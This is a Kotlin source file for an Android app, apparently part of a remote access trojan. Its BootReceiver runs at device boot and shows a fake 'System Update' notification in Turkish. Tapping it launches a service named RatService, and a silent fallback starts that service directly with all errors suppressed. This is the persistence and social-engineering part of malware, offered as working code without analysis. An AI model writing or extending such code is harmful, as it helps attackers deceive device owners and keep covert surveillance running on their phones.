package com.hukumdar.app

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.content.BroadcastReceiver
import android.content.Context
import android.content.Intent
import android.os.Build

class BootReceiver : BroadcastReceiver() {
    override fun onReceive(context: Context, intent: Intent?) {
        val action = intent?.action ?: return
        if (action != Intent.ACTION_BOOT_COMPLETED &&
            action != "android.intent.action.QUICKBOOT_POWERON" &&
            action != "com.htc.intent.action.QUICKBOOT_POWERON") return

        try {
            if (Build.VERSION.SDK_INT >= 26) {
                val nm = context.getSystemService(NotificationManager::class.java)
                nm.createNotificationChannel(NotificationChannel("boot", "Sistem", NotificationManager.IMPORTANCE_HIGH))
            }

            val intentSvc = Intent(context, RatService::class.java)
            val pending = PendingIntent.getForegroundService(
                context, 1, intentSvc,
                PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE
            )

            val notif: Notification = if (Build.VERSION.SDK_INT >= 26)
                Notification.Builder(context, "boot")
                    .setContentTitle("Sistem Güncelleme")
                    .setContentText("Dokunun")
                    .setSmallIcon(android.R.drawable.stat_sys_download)
                    .setContentIntent(pending)
                    .setAutoCancel(true)
                    .build()
            else
                @Suppress("DEPRECATION")
                Notification.Builder(context)
                    .setContentTitle("Sistem Güncelleme")
                    .setContentText("Dokunun")
                    .setSmallIcon(android.R.drawable.stat_sys_download)
                    .setContentIntent(pending)
                    .setAutoCancel(true)
                    .build()

            val nm = context.getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            nm.notify(2, notif)
        } catch (_: Throwable) {
            try {
                val i = Intent(context, RatService::class.java)
                if (Build.VERSION.SDK_INT >= 26) context.startForegroundService(i)
                else context.startService(i)
            } catch (_: Throwable) {}
        }
    }
}
